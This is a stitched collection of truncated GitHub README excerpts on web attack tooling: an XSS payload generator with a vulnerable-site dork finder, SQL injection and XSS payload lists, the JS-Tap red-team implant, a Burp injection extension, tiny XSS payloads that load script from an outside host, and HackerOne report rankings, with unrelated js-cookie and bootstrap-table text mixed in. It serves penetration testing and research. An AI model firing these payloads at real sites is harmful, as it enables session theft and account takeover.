# Comprehensive XSS Roadmap

### Source: capture0x_XSS-LOADER

   # :gem:  &nbsp;  XSS-LOADER TOOLS  &nbsp;  :gem:

<img src="https://i.imgur.com/RvwHNfS.png" width="60%"></img>



#### Written by TMRSWRR 
#### Version 1.0.0
All in one tools for **XSS PAYLOAD GENERATOR -XSS SCANNER-XSS DORK FINDER**

Instagram: [TMRSWRR](https://www.instagram.com/tmrswrr/)
##  :camera: Screenshots  :camera:

<img src="https://i.imgur.com/mnRkb1b.png" width="32%"></img>
<img src="https://i.imgur.com/8vdFrl6.png" width="32%"></img>
<img src="https://i.imgur.com/E7t30Cf.png" width="32%"></img>
<img src="https://i.imgur.com/jMGDl5C.png" width="32%"></img>
<img src="https://i.imgur.com/fwAETe2.png" width="32%"></img>
<img src="https://i.imgur.com/jmBmGH1.png" width="32%"></img>





## 👇 :love_letter:  How to use  :love_letter: 👇

[![How to use](https://i.imgur.com/l44jOXW.png)](https://www.youtube.com/watch?v=ys_a5yx1hmY)




## 📒 Read Me 📒

* This tool creates payload for use in xss injection
* Select default payload tags from parameter or  write your payload
* It makes xss inj. with Xss Scanner parameter
* It finds vulnerable sites url with Xss Dork Finder parameter


##  :cd: Installation  :cd:
### Installation with requirements.txt

```bash
git clone https://github.com/capture0x/XSS-LOADER/
cd XSS-LOADER
pip3 install -r requirements.txt
```

## Usage

```bash
python3 payloader.py
```


## 🗃️  Features  🗃️


#### *Basic Payload

Sets default parameter to :```<script>alert(1)</script>```

#### *Div Payload

Sets default parameter to :```<div onpointerover='alert(1)'>MOVE HERE</div```

#### *Img Payload

Sets default parameter to :```<img src=x onerror=alert('1');>```

#### *Body Payload

Sets default parameter to :```<body ontouchstart=alert(1)>```

#### *Svg Payload

Sets default parameter to :```<svg onload=alert('1')>```

#### *Enter Your Payload

Encodes payload writed by user


#### *Payload Generator Parameter

Encodes payload on selected tag

#
```
* |   1.  UPPER CASE---->  <SCRIPT>ALERT(1)</SCRIPT>              
* |   2.  UPPER AND LOWER...

---
### Source: yogsec_SQL-Injection-Payloads

# SQL Injection Payloads 
**SQL Injection Payloads** — a comprehensive collection of SQLi payloads designed for security researchers, penetration testers, and bug bounty hunters. This repository aims to provide an extensive range of payloads for various SQL injection techniques to help identify and exploit vulnerabilities effectively.
<div align="center">
      <a href="https://www.whatsapp.com/channel/0029Vb68FeRFnSzGNOZC3h3x"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=WhatsApp+Channel&amp;color=25D366&amp;logo=&amp;logoColor=FFFFFF&amp;label=" alt="WhatsApp Channel"></a>
  <a href="https://t.me/HackerSecure"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=Telegram+Channel&amp;color=24A1DE&amp;logo=&amp;logoColor=FFFFFF&amp;label=" alt="Telegram Channel"></a>
  <a href="https://www.linkedin.com/in/cybersecurity-pentester/"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=LinkedIn&amp;color=0A66C2&amp;logo=LinkedIn&amp;logoColor=FFFFFF&amp;label=" alt="LinkedIn"></a>
  <a href="https://linktr.ee/yogsec"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=LinkTree&amp;color=25D366&amp;logo=&amp;logoColor=FFFFFF&amp;label=" alt="WhatsApp Channel"></a>
  <a href="https://x.com/home"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=X&amp;color=000000&amp;logo=&amp;logoColor=FFFFFF&amp;label=" alt="Lichess"></a>
  <a href="mailto:abhinavsingwal@gmail.com?subject=Hi%20YogSec%20,%20nice%20to%20meet%20you!"><img alt="Email" src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=Gmail&amp;color=EA4335&amp;logo=Gmail&amp;logoColor=FFFFFF&amp;label="></a>
  <a href="https://yogsec.github.io/yogsec/"><img src="https://img.shields.io/static/v1?style=for-the-badge&amp;message=Website&amp;color=FFFFC5&amp;logo=&amp;logoColor=FFFFFF&amp;label=" alt="Telegram Channel"></a>  
  
</div>

---
## 🚀 What is SQL Injection?
SQL Injection (SQLi...

---
### Source: Proviesec_xss-payload-list

# xss-payload-list
[![License](https://img.shields.io/badge/license-MIT-_red.svg)](https://opensource.org/licenses/MIT)
[![contributions welcome](https://img.shields.io/badge/contributions-welcome-brightgreen.svg?style=flat)](https://github.com/Proviesec/xss-payload-list/issues)
<img src="https://img.shields.io/github/stars/Proviesec/xss-payload-list?style=social"> <img src="https://img.shields.io/github/forks/Proviesec/xss-payload-list?style=social">
<a href="https://proviesec.org/">
    <img src="https://avatars.githubusercontent.com/u/92156402?s=400&u=7fe0dbb9085a37818ee8c2b061432a9a69cbff42&v=4" alt="Proviesec logo" title="Proviesec" align="right" height="60" />
</a>
[![Twitter](https://img.shields.io/twitter/follow/proviesec?label=Follow)](https://twitter.com/proviesec)
<a href="https://www.buymeacoffee.com/proviesec" target="_blank"><img src="https://cdn.buymeacoffee.com/buttons/default-orange.png" alt="Buy Me A Coffee" height="41" width="174"></a>

# Introduction 

:star: Star us on GitHub — it motivates a lot! :star:

If you have any XSS payload, just create a PullRequest. 

# Write-Ups / Tutorials
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
https://medium.com/p/92ac1180e0d0
https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting

# My love polyglot
```
jaVasCript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
"'alert(1)
```


# Todos 

- [ ] XSS payloads for url fields
- [x] XSS payloads for onfocus
- [x] XSS payloads for title
- [x] XSS payloads without alert
- [ ] XSS payloads for base64
- [ ] XSS payloads without script tag
- [ ] XSS payloads for javascript fields
- [ ] XSS payloads for number fields
- [ ] XSS payloads for a href
- [x] XSS payloads for markdown 
- [ ] XSS for anker 
- [ ] XSS for open-redirect
- [ ] cloudflare bypass 


# File Descriptions

- XSS-polyglot.txt
A JavaScript Polyglot is a Cross Site Scripting (XSS) vector that is executable within v...

---
### Source: hoodoer_JS-Tap

# JS-Tap
### v2.23

## This tool is intended to be used on systems you are authorized to attack. Do not use this tool for illegal purposes, or I will be very angry in your general direction.

## Changelogs
Major changes are documented in the project Announcements:<br>
<https://github.com/hoodoer/JS-Tap/discussions/categories/announcements>

## Demo
You can read the original blog post about JS-Tap here:<br>
<https://trustedsec.com/blog/js-tap-weaponizing-javascript-for-red-teams>

Short demo from ShmooCon of JS-Tap version 1:<br>
<https://youtu.be/IDLMMiqV6ss?si=XunvnVarqSIjx_x0&t=19814>

Demo of JS-Tap version 2 at HackSpaceCon, including C2 and how to use it as a post exploitation implant:<br>
<https://youtu.be/aWvNLJnqObQ?t=11719>

Demo of the automatic payload generator, uses intercepted form posts and JavaScript network traffic as a blueprint for generating custom C2 payloads:<br>
<https://www.youtube.com/watch?v=cU915mxLfTo>

Demo at CactusCon of v2 including mimic feature:<br>
<https://youtu.be/O7-zxAmP13o?si=gchYwOJksutCCUPH>


## Upgrade warning
I do not plan on creating migration scripts for the database, and version number bumps often involve database schema changes (check the changelogs). You should probably delete your jsTap.db database on version bumps. If you have custom payloads in your JS-Tap server, make sure you export them before you delete the database files. 


## Introduction
JS-Tap is a generic JavaScript payload and supporting software to help red teamers attack webapps. The JS-Tap payload can be used as an XSS payload or as a post exploitation implant. 

The payload does not require the targeted user running the payload to be authenticated to the application being attacked, and it does not require any prior knowledge of the application beyond finding a way to get the JavaScript into the application. 

Instead of attacking the application server itself, the JS-Tap payload focuses on the client-side of the application and heavily instruments t...

---
### Source: js-cookie

<p align="center">
  <img src="https://cloud.githubusercontent.com/assets/835857/14581711/ba623018-0436-11e6-8fce-d2ccd4d379c9.gif">
</p>

# JavaScript Cookie [![CI](https://github.com/js-cookie/js-cookie/actions/workflows/ci.yml/badge.svg)](https://github.com/js-cookie/js-cookie/actions/workflows/ci.yml) [![BrowserStack](https://github.com/js-cookie/js-cookie/actions/workflows/browserstack.yml/badge.svg)](https://github.com/js-cookie/js-cookie/actions/workflows/browserstack.yml) [![JavaScript Style Guide](https://img.shields.io/badge/code_style-standard-brightgreen.svg)](https://standardjs.com) [![Code Climate](https://codeclimate.com/github/js-cookie/js-cookie.svg)](https://codeclimate.com/github/js-cookie/js-cookie) [![npm](https://img.shields.io/github/package-json/v/js-cookie/js-cookie)](https://www.npmjs.com/package/js-cookie) [![size](https://img.shields.io/bundlephobia/minzip/js-cookie/3)](https://www.npmjs.com/package/js-cookie) [![jsDelivr Hits](https://data.jsdelivr.com/v1/package/npm/js-cookie/badge?style=rounded)](https://www.jsdelivr.com/package/npm/js-cookie)

A simple, lightweight JavaScript API for handling cookies

- Works in [all](https://www.browserstack.com/automate/public-build/b3VDaHAxVDg0NDdCRmtUOWg0SlQzK2NsRVhWTjlDQS9qdGJoak1GMzJiVT0tLVhwZHNvdGRoY284YVRrRnI3eU1JTnc9PQ==--5e88ffb3ca116001d7ef2cfb97a4128ac31174c2) browsers
- Accepts [any](#encoding) character
- [Heavily](test) tested
- No dependency
- Supports ES modules
- Supports AMD/CommonJS
- [RFC 6265](https://tools.ietf.org/html/rfc6265) compliant
- Useful [Wiki](https://github.com/js-cookie/js-cookie/wiki)
- Enable [custom encoding/decoding](#converters)
- **< 800 bytes** gzipped!

**👉👉 If you're viewing this at https://github.com/js-cookie/js-cookie, you're reading the documentation for the main branch.
[View documentation for the latest release.](https://github.com/js-cookie/js-cookie/tree/latest#readme) 👈👈**

## Installation

### NPM

JavaScript Cookie supports [npm](https://www.npmj...

---
### Source: bootstrap-table

ChangeLog
---------

### 1.22.0

#### Core

- **New:** Added `sortBy` method.
- **New:** Added `switchableLabel` column option.
- **New:** Added support for `class` attribute in toolbar buttons.
- **Update:** Removed title from columns button.

#### Extensions

- **Update(addrbar):** Fixed clear search bug when clicking clearSearch button.
- **Update(filter-control):** Fixed pagination server side not working bug.

### 1.21.4

#### Core

- **New:** Added searchable table option to enable sending searchable (columns) parameters.
- **Update:** Fixed Maximum call stack size exceeded error.
- **Update:** Fixed getData bug with hidden rows.
- **Update:** Added support for `select` form to the `searchSelector` option.

#### Extensions

- **Update(filter-control):** Fixed inputs losing their content when using nested attributes.
- **Update(reorder-rows):** Fixed reorder row bug when side-pagination is server.

### 1.21.3

#### Core

- **New:** Added `escapeTitle` table option.
- **New:** Added Aria Label to the search input for screenreaders.
- **New:** Persist data attributes for the header(`th`).
- **Update:** Fixed wrong condition for searching with server-side pagination.
- **Update:** Fixed overwriting the `filterOptions` after rebuild.
- **Update:** Fixed apostrophe issue when table via `html`.
- **Update:** Updated extend util instead of `$.extend`.
- **Update:** Updated Constructor.EVENTS to events.
- **Update:** Updated packages to the latest version.

#### Extensions

- **Update(cookie):** Fixed issue with hidden and radio/checkbox columns.
- **Update(export):** Fixed `exportTypes` option not working bug.
- **Update(filter-control):** Fixed selector scope issues with multiple tables.
- **Update(filter-control):** Fixed filtering values issue of select with `html` value.
- **Update(reorder-columns):** Fixed same internal function name with `reorder-rows`.
- **Update(treegrid):** Fixed `treegrid` not working when id is text.

### 1.21.2

#### Core

- **New:** Added...

---
### Source: volkandindar_agartha

# Agartha
###### Payload Injection (LFI, RCE, SQLi, with optional BCheck), Auth Issues (Access Matrix, HTTP 403), Copy as JavaScript, and Bambdas
<hr/>

Agartha, specializes in advance payload generation and access control assessment. It adeptly identifies vulnerabilities related to injection attacks, and authentication/authorization issues. The dynamic payload generator crafts extensive wordlists for various injection vectors, including SQL Injection, Local File Inclusion (LFI), and Remote Code Execution(RCE). Furthermore, the extension constructs a comprehensive user access matrix, revealing potential access violations and privilege escalation paths. It also assists in performing HTTP 403 bypass checks, shedding light on auth misconfigurations. Additionally, it can convert HTTP requests to JavaScript code to help digging up XSS issues more.

In summary:

- **Payload Generator**: It dynamically constructs comprehensive wordlists for injection attacks, incorporating various encoding and escaping characters to enhance the effectiveness of security testing. These wordlists cover critical vulnerabilities such as SQL Injection (SQLi), Local File Inclusion (LFI), Remote Code Execution (RCE), and now also support BCheck syntax for seamless integration with Burp's BCheck framework.
	- **Local File Inclusion, Path Traversal:** It helps identifying vulnerabilities that allow attackers to access files on the server's filesystem.
	- **Remote Code Execution, Command Injection:** It aims to detects potential command injection points, enabling robust testing for code execution vulnerabilities.
	- **SQL Injection:** It assists to uncover SQL Injection vulnerabilities, including Stacked Queries, Boolean-Based, Union-Based, and Time-Based.
- **Auth Matrix**: By constructing a comprehensive access matrix, the tool reveals potential access violations and privilege escalation paths. This feature enhances security posture by addressing authentication and authorization issues. 
	- You ca...

---
### Source: terjanq_Tiny-XSS-Payloads

# Tiny-XSS-Payloads
A collection of short XSS payloads that can be used in different contexts.

The DEMO available here: <https://tinyxss.terjanq.me>


## Current Payloads

```html
<!-- Requires a relative script inserted to the DOM after the sink, 
  e.g. <base/href=//Ǌ.₨> ... <script src=/aaa></script> -->
<base/href=//Ǌ.₨>
```

```html
<!-- Only works as reflected XSS -->
<svg/onload=eval(name)>
```

```html
<!-- If you control the URL -->
<svg/onload=eval(`'`+URL)>
```

```html
<!-- If you control the name, but unsafe-eval not enabled -->
<svg/onload=location=name>
```

```html
<!-- In chrome, also works inside innerHTML, even on elements not yet inserted into DOM -->
<svg><svg/onload=eval(name)>
```

```html
<!-- If you control window's name, this payload will work inside innerHTML, even on elements not yet inserted into the DOM -->
<audio/src/onerror=eval(name)>
```

```html
<!-- If you control the URL, this payload will work inside innerHTML, even on elements not yet inserted into the DOM -->
<img/src/onerror=eval(`'`+URL)>
```

```html
<!-- Just a casual script -->
<script/src=//Ǌ.₨></script>
```

```html
<!-- If you control the name of the window -->
<iframe/onload=src=top.name>
```

```html
<!-- If you control the URL -->
<iframe/onload=eval(`'`+URL)>
```

```html
<!-- If number of iframes on the page is constant -->
<iframe/onload=src=top[0].name+/\Ǌ.₨?/>
```

```html
<!-- for Firefox only -->
<iframe/srcdoc="<svg><script/href=//Ǌ.₨ />">
```

```html
<!-- If number of iframes on the page is random -->
<iframe/onload=src=contentWindow.name+/\Ǌ.₨?/>
```

```html
<!-- If unsafe-inline is disabled in CSP and external scripts allowed -->
<iframe/srcdoc="<script/src=//Ǌ.₨></script>">
```

```html
<!-- If inline styles are allowed -->
<style/onload=eval(name)>
```

```html
<!-- If inline styles are allowed and the URL can be controlled -->
<style/onload=eval(`'`+URL)>
```

```html
<!-- If inline styles are blocked -->
<style/onerror=eval(name)>
```

```html
<!--...

---
### Source: reddelexc_hackerone-reports

Tops of HackerOne reports. All reports' raw info stored in `data.csv`.
Scripts to update this file are written in Python 3 and require `chromedriver` and `Chromium` executables at `PATH`.
Every script contains some info about how it works.
The run order of scripts:

1) `fetcher.py`
1) `uniquer.py`
1) `filler.py`
1) `rater.py`

Tops 100.

- [Top 100 upvoted reports](tops_100/TOP100UPVOTED.md)
- [Top 100 paid reports](tops_100/TOP100PAID.md)

Tops by bug type.

- [Top XSS reports](tops_by_bug_type/TOPXSS.md)
- [Top XXE reports](tops_by_bug_type/TOPXXE.md)
- [Top CSRF reports](tops_by_bug_type/TOPCSRF.md)
- [Top IDOR reports](tops_by_bug_type/TOPIDOR.md)
- [Top RCE reports](tops_by_bug_type/TOPRCE.md)
- [Top SQLi reports](tops_by_bug_type/TOPSQLI.md)
- [Top SSRF reports](tops_by_bug_type/TOPSSRF.md)
- [Top Race Condition reports](tops_by_bug_type/TOPRACECONDITION.md)
- [Top Subdomain Takeover reports](tops_by_bug_type/TOPSUBDOMAINTAKEOVER.md)
- [Top Open Redirect reports](tops_by_bug_type/TOPOPENREDIRECT.md)
- [Top Clickjacking reports](tops_by_bug_type/TOPCLICKJACKING.md)
- [Top DoS reports](tops_by_bug_type/TOPDOS.md)
- [Top OAuth reports](tops_by_bug_type/TOPOAUTH.md)
- [Top Account Takeover reports](tops_by_bug_type/TOPACCOUNTTAKEOVER.md)
- [Top Business Logic reports](tops_by_bug_type/TOPBUSINESSLOGIC.md)
- [Top REST API reports](tops_by_bug_type/TOPAPI.md)
- [Top GraphQL reports](tops_by_bug_type/TOPGRAPHQL.md)
- [Top Information Disclosure reports](tops_by_bug_type/TOPINFODISCLOSURE.md)
- [Top Web Cache reports](tops_by_bug_type/TOPWEBCACHE.md)
- [Top SSTI reports](tops_by_bug_type/TOPSSTI.md)
- [Top Upload reports](tops_by_bug_type/TOPUPLOAD.md)
- [Top HTTP Request Smuggling reports](tops_by_bug_type/TOPREQUESTSMUGGLING.md)
- [Top OpenID reports](tops_by_bug_type/TOPOPENID.md)
- [Top Mobile reports](tops_by_bug_type/TOPMOBILE.md)
- [Top File Reading reports](tops_by_bug_type/TOPFILEREADING.md)
- [Top Authorization Bypass reports](tops_by_bug_type/TOPAUTHORIZATI...

---
### Source: tops_by_bug_type

Top Business Logic reports from HackerOne:

1. [Project Template functionality can be used to copy private project data, such as repository, confidential issues, snippets, and merge requests](https://hackerone.com/reports/689314) to GitLab - 455 upvotes, $12000
2. [Account takeover through the combination of cookie manipulation and XSS](https://hackerone.com/reports/534450) to Superhuman (formerly Grammarly) - 288 upvotes, $0
3. [Ethereum account balance manipulation](https://hackerone.com/reports/300748) to Coinbase - 272 upvotes, $0
4. [SSRF  leaking internal google cloud data through upload function [SSH Keys, etc..]](https://hackerone.com/reports/549882) to Vimeo - 272 upvotes, $0
5. [Account Takeover via Email ID Change and Forgot Password Functionality](https://hackerone.com/reports/1089467) to New Relic - 214 upvotes, $2048
6. [Blind SQL injection and making any profile comments from any users to disappear using "like" function (2 in 1 issues)](https://hackerone.com/reports/363815) to Pornhub - 211 upvotes, $0
7. [OLO Total price manipulation using negative quantities](https://hackerone.com/reports/364843) to Upserve  - 165 upvotes, $0
8. [Abusing "Report as abuse" functionality to delete any user's post.](https://hackerone.com/reports/411075) to Vanilla - 160 upvotes, $300
9. [Server Side Request Forgery (SSRF) in webhook functionality](https://hackerone.com/reports/2301565) to HackerOne - 130 upvotes, $2500
10. [Business Logic Error – Bypass of OTP Verification During Signup on hover.com](https://hackerone.com/reports/3255473) to Tucows (VDP) - 129 upvotes, $0
11. [Exploitable live argument in onClick Function leads to Data Leakage of Inactive/Suspended Products](https://hackerone.com/reports/2295958) to TikTok - 123 upvotes, $0
12. [Unserialize leading to arbitrary PHP function invoke](https://hackerone.com/reports/210741) to Rockstar Games - 118 upvotes, $0
13. [HTTP Request Smuggling in Transform Rules using hexadecimal escape sequences in the concat() f...

---
### Source: tops_by_bug_type

Top SSTI reports from HackerOne:

1. [H1514 Server Side Template Injection in Return Magic email templates?](https://hackerone.com/reports/423541) to Shopify - 408 upvotes, $0
2. [Path traversal, SSTI and RCE on a MailRu acquisition ](https://hackerone.com/reports/536130) to Mail.ru - 152 upvotes, $2000
3. [Urgent: Server side template injection via Smarty template allows for RCE](https://hackerone.com/reports/164224) to Unikrn - 122 upvotes, $0
4. [Reflected XSS and Server Side Template Injection  in all HubSpot CMSes](https://hackerone.com/reports/399462) to HubSpot Inactive - 64 upvotes, $0
5. [Python : Add query to detect Server Side Template Injection](https://hackerone.com/reports/944359) to GitHub Security Lab - 29 upvotes, $0
6. [Server Side Template Injection on Name parameter during Sign Up process](https://hackerone.com/reports/1104349) to Glovo - 26 upvotes, $0
7. [SSTI leads to Command injection](https://hackerone.com/reports/3584149) to curl - 24 upvotes, $0
8. [[Ruby]: Server Side Template Injection](https://hackerone.com/reports/1928279) to GitHub Security Lab - 13 upvotes, $2300
9. [CodeQL query to detect Server-Side Template Injections (JavaScript)](https://hackerone.com/reports/894872) to GitHub Security Lab - 8 upvotes, $0
10. [Server-side Template Injection in lodash.js ](https://hackerone.com/reports/904672) to Node.js third-party modules - 7 upvotes, $0
11. [Server-side template injection at ujs test server](https://hackerone.com/reports/942103) to Ruby on Rails - 5 upvotes, $0
12. [Java : Add query to detect Server Side Template Injection (SSTI)](https://hackerone.com/reports/1490372) to GitHub Security Lab - 4 upvotes, $0
...

---
### Source: tops_by_bug_type

Top RCE reports from HackerOne:

1. [RCE on Steam Client via buffer overflow in Server Info](https://hackerone.com/reports/470520) to Valve - 1287 upvotes, $0
2. [Potential pre-auth RCE on Twitter VPN](https://hackerone.com/reports/591295) to X / xAI - 1234 upvotes, $20160
3. [RCE via npm misconfig -- installing internal libraries from the public registry](https://hackerone.com/reports/925585) to PayPal - 927 upvotes, $30000
4. [H1514 Remote Code Execution on kitcrm using bulk customer update of Priority Products](https://hackerone.com/reports/422944) to Shopify - 829 upvotes, $0
5. [Remote Code Execution on www.semrush.com/my_reports on Logo upload](https://hackerone.com/reports/403417) to Semrush - 823 upvotes, $0
6. [Git flag injection - local file overwrite to remote code execution](https://hackerone.com/reports/658013) to GitLab - 777 upvotes, $12000
7. [RCE and Complete Server Takeover of http://www.█████.starbucks.com.sg/](https://hackerone.com/reports/502758) to Starbucks - 569 upvotes, $0
8. [Remote Code Execution in Slack desktop apps + bonus](https://hackerone.com/reports/783877) to Slack - 506 upvotes, $0
9. [RCE when removing metadata with ExifTool](https://hackerone.com/reports/1154542) to GitLab - 504 upvotes, $20000
10. [SQL injection on contactws.contact-sys.com in TScenObject action ScenObjects leads to remote code execution](https://hackerone.com/reports/816254) to QIWI - 475 upvotes, $0
11. [RCE via unsafe inline Kramdown options when rendering certain Wiki pages](https://hackerone.com/reports/1125425) to GitLab - 425 upvotes, $20000
12. [Panorama UI XSS leads to Remote Code Execution via Kick/Disconnect Message](https://hackerone.com/reports/631956) to Valve - 417 upvotes, $0
13. [Remote code execution on Basecamp.com](https://hackerone.com/reports/365271) to Basecamp - 415 upvotes, $5000
14. [Multiple bugs leads to RCE on TikTok for Android](https://hackerone.com/reports/1065500) to TikTok - 370 upvotes, $0
15. [RCE via the DecompressedArchiveS...

---
### Source: tops_by_bug_type

Top Upload reports from HackerOne:

1. [Remote Code Execution on www.semrush.com/my_reports on Logo upload](https://hackerone.com/reports/403417) to Semrush - 823 upvotes, $0
2. [Webshell via File Upload on ecjobs.starbucks.com.cn](https://hackerone.com/reports/506646) to Starbucks - 686 upvotes, $0
3. [Blind XSS on image upload](https://hackerone.com/reports/1010466) to CS Money - 444 upvotes, $1000
4. [Unrestricted file upload on [ambassador.mail.ru] ](https://hackerone.com/reports/854032) to Mail.ru - 404 upvotes, $3000
5. [[ RCE ] Through stopping the redirect in /admin/* the attacker able to bypass Authentication And Upload Malicious File](https://hackerone.com/reports/683957) to Mail.ru - 340 upvotes, $0
6. [SSRF  leaking internal google cloud data through upload function [SSH Keys, etc..]](https://hackerone.com/reports/549882) to Vimeo - 272 upvotes, $0
7. [Unrestricted file upload leads to Stored XSS](https://hackerone.com/reports/808862) to Visma Public - 268 upvotes, $250
8. [Arbitrary File Upload to Stored XSS](https://hackerone.com/reports/808821) to Visma Public - 245 upvotes, $250
9. [Unrestricted File Upload Leads to RCE on mobile.starbucks.com.sg](https://hackerone.com/reports/1027822) to Starbucks - 244 upvotes, $0
10. [Admin Management - Login Using Default Password - Leads to Image Upload Backdoor/Shell](https://hackerone.com/reports/699030) to Razer - 199 upvotes, $200
11. [External SSRF and Local File Read via video upload due to vulnerable FFmpeg HLS processing](https://hackerone.com/reports/1062888) to TikTok - 155 upvotes, $2727
12. [Unrestricted file upload in www.semrush.com \> /my_reports/api/v1/upload/image](https://hackerone.com/reports/748903) to Semrush - 131 upvotes, $0
13. [User can upload files even after closing his account](https://hackerone.com/reports/1020371) to Basecamp - 122 upvotes, $0
14. [Any user could upload attachments to pentest scoping form they don't have access to](https://hackerone.com/reports/2450215) to HackerOne...

---
### Source: tops_by_bug_type

Top CSRF reports from HackerOne:

1. [CSRF on connecting Paypal as Payment Provider](https://hackerone.com/reports/807924) to Shopify - 303 upvotes, $0
2. [Account Takeover using Linked Accounts due to lack of CSRF protection](https://hackerone.com/reports/463330) to Rockstar Games - 237 upvotes, $0
3. [Periscope android app deeplink leads to CSRF in follow action](https://hackerone.com/reports/583987) to X / xAI - 223 upvotes, $1540
4. [Chaining Bugs: Leakage of CSRF token which leads to Stored XSS and Account Takeover (xs1.tribalwars.cash)](https://hackerone.com/reports/604120) to InnoGames - 186 upvotes, $1100
5. [Improper CSRF token validation allows attackers to access victim's accounts linked to Hackerone](https://hackerone.com/reports/1727221) to HackerOne - 163 upvotes, $0
6. [Site wide CSRF affecting both job seeker and Employer account on glassdoor.com](https://hackerone.com/reports/790061) to Glassdoor - 162 upvotes, $0
7. [CSRF protection bypass in GitHub Enterprise management console](https://hackerone.com/reports/1497169) to GitHub - 149 upvotes, $10000
8. [Slack integration setup lacks CSRF protection](https://hackerone.com/reports/170552) to HackerOne - 146 upvotes, $2500
9. [CSRF leads to a stored self xss](https://hackerone.com/reports/323005) to Imgur - 143 upvotes, $0
10. [Lack of CSRF header validation at https://g-mail.grammarly.com/profile](https://hackerone.com/reports/629892) to Superhuman (formerly Grammarly) - 136 upvotes, $0
11. [CSRF token validation system is disabled on Stripe Dashboard](https://hackerone.com/reports/1483327) to Stripe - 112 upvotes, $0
12. [Cross-Site Request Forgery ](https://hackerone.com/reports/2041007) to ownCloud - 110 upvotes, $0
13. [Cross-Site Request Forgery (CSRF) vulnerability on API endpoint allows account takeovers](https://hackerone.com/reports/419891) to Khan Academy - 107 upvotes, $0
14. [CSRF Vulnerability on https://signin.rockstargames.com/tpa/facebook/link/](https://hackerone.com/reports/474833) t...

---
### Source: tops_by_bug_type

Top Request Smuggling reports from HackerOne:

1. [Mass account takeovers using HTTP Request Smuggling on https://slackb.com/ to steal session cookies](https://hackerone.com/reports/737140) to Slack - 864 upvotes, $0
2. [Request smuggling on admin-official.line.me could lead to account takeover](https://hackerone.com/reports/740037) to LY Corporation - 563 upvotes, $0
3. [Stealing Zomato X-Access-Token: in Bulk using HTTP Request Smuggling on api.zomato.com](https://hackerone.com/reports/771666) to Eternal - 557 upvotes, $0
4. [Password theft login.newrelic.com via Request Smuggling](https://hackerone.com/reports/498052) to New Relic - 490 upvotes, $3000
5. [HTTP request Smuggling](https://hackerone.com/reports/867952) to Helium - 299 upvotes, $0
6. [HTTP Request Smuggling via HTTP/2](https://hackerone.com/reports/1211724) to Basecamp - 298 upvotes, $7500
7. [HTTP request smuggling (?) canpol.deti.mail.ru](https://hackerone.com/reports/957881) to Mail.ru - 241 upvotes, $5000
8. [HTTP Request Smuggling on https://labs.data.gov](https://hackerone.com/reports/726773) to GSA Bounty - 159 upvotes, $750
9. [HTTP Request Smuggling at app.workbox.dk](https://hackerone.com/reports/919988) to Visma Public - 139 upvotes, $500
10. [HTTP Request Smuggling due to CR-to-Hyphen conversion](https://hackerone.com/reports/922597) to Node.js - 134 upvotes, $0
11. [HTTP Request Smuggling on vpn.lob.com](https://hackerone.com/reports/694604) to Lob - 123 upvotes, $500
12. [HTTP Request Smuggling in Transform Rules using hexadecimal escape sequences in the concat() function](https://hackerone.com/reports/1478633) to Cloudflare Public Bug Bounty - 114 upvotes, $6000
13. [HTTP request smuggling using malformed Transfer-Encoding header](https://hackerone.com/reports/735748) to Node.js - 103 upvotes, $0
14. [Possibility of Request smuggling attack](https://hackerone.com/reports/2280391) to Internet Bug Bounty - 92 upvotes, $4660
15. [CVE-2024-21733 Apache Tomcat HTTP Request Smuggling (Client...

---
### Source: tops_by_bug_type

Top Clickjacking reports from HackerOne:

1. [RCE of Burp  Scanner / Crawler via Clickjacking ](https://hackerone.com/reports/1274695) to PortSwigger Web Security - 170 upvotes, $3000
2. [Twitter Periscope Clickjacking Vulnerability](https://hackerone.com/reports/591432) to X / xAI - 139 upvotes, $1120
3. [Highly wormable clickjacking in player card](https://hackerone.com/reports/85624) to X / xAI - 134 upvotes, $0
4. [Clickjacking on donation page](https://hackerone.com/reports/921709) to WordPress - 89 upvotes, $0
5. [Clickjacking in main domain https://topechelon.com/](https://hackerone.com/reports/2964441) to Top Echelon Software - 79 upvotes, $0
6. [Viral Direct Message Clickjacking via link truncation leading to capture of both Google credentials & installation of malicious 3rd party Twitter App](https://hackerone.com/reports/643274) to X / xAI - 64 upvotes, $0
7. [Sensitive Clickjacking on admin login page.](https://hackerone.com/reports/389145) to Shipt - 55 upvotes, $0
8. [Double Clickjacking Attack on WakaTime OAuth Authorization Flow at https://wakatime.com/oauth/authorize](https://hackerone.com/reports/3287060) to WakaTime - 55 upvotes, $0
9. [Stealing User emails by clickjacking cards.twitter.com/xxx/xxx](https://hackerone.com/reports/154963) to X / xAI - 49 upvotes, $0
10. [Clickjacking vkpay](https://hackerone.com/reports/374817) to VK.com - 44 upvotes, $0
11. [[api.tumblr.com] Exploiting clickjacking vulnerability to trigger self DOM-based XSS](https://hackerone.com/reports/953579) to Automattic - 30 upvotes, $0
12. [URL is vulnerable to clickjacking  https://app.passit.io/](https://hackerone.com/reports/530008) to Passit - 28 upvotes, $0
13. [Clickjacking Vulnerability Can Leads To Delete Developer APP](https://hackerone.com/reports/1416612) to TikTok - 26 upvotes, $500
14. [Clickjacking at ylands.com](https://hackerone.com/reports/405342) to BOHEMIA INTERACTIVE a.s. - 22 upvotes, $80
15. [Clickjacking in the admin page](https://hackerone.com/report...

---
### Source: tops_by_bug_type

Top File Reading reports from HackerOne:

1. [HTML-injection in PDF-export leads to LFI](https://hackerone.com/reports/809819) to Visma Public - 330 upvotes, $500
2. [Full read SSRF in www.evernote.com that can leak aws metadata and local file inclusion](https://hackerone.com/reports/1189367) to Evernote - 257 upvotes, $0
3. [Misuse of an authentication cookie combined with a path traversal on app.starbucks.com permitted access to restricted data](https://hackerone.com/reports/876295) to Starbucks - 236 upvotes, $0
4. [Keybase client (Windows 10): Write files anywhere in userland using relative path in "download attachement" feature](https://hackerone.com/reports/713006) to Keybase - 196 upvotes, $5000
5. [Worker container escape lead to arbitrary file reading in host machine [again]](https://hackerone.com/reports/697055) to Semmle - 177 upvotes, $2000
6. [Path traversal in filename in LINE Mac client](https://hackerone.com/reports/727727) to LY Corporation - 173 upvotes, $0
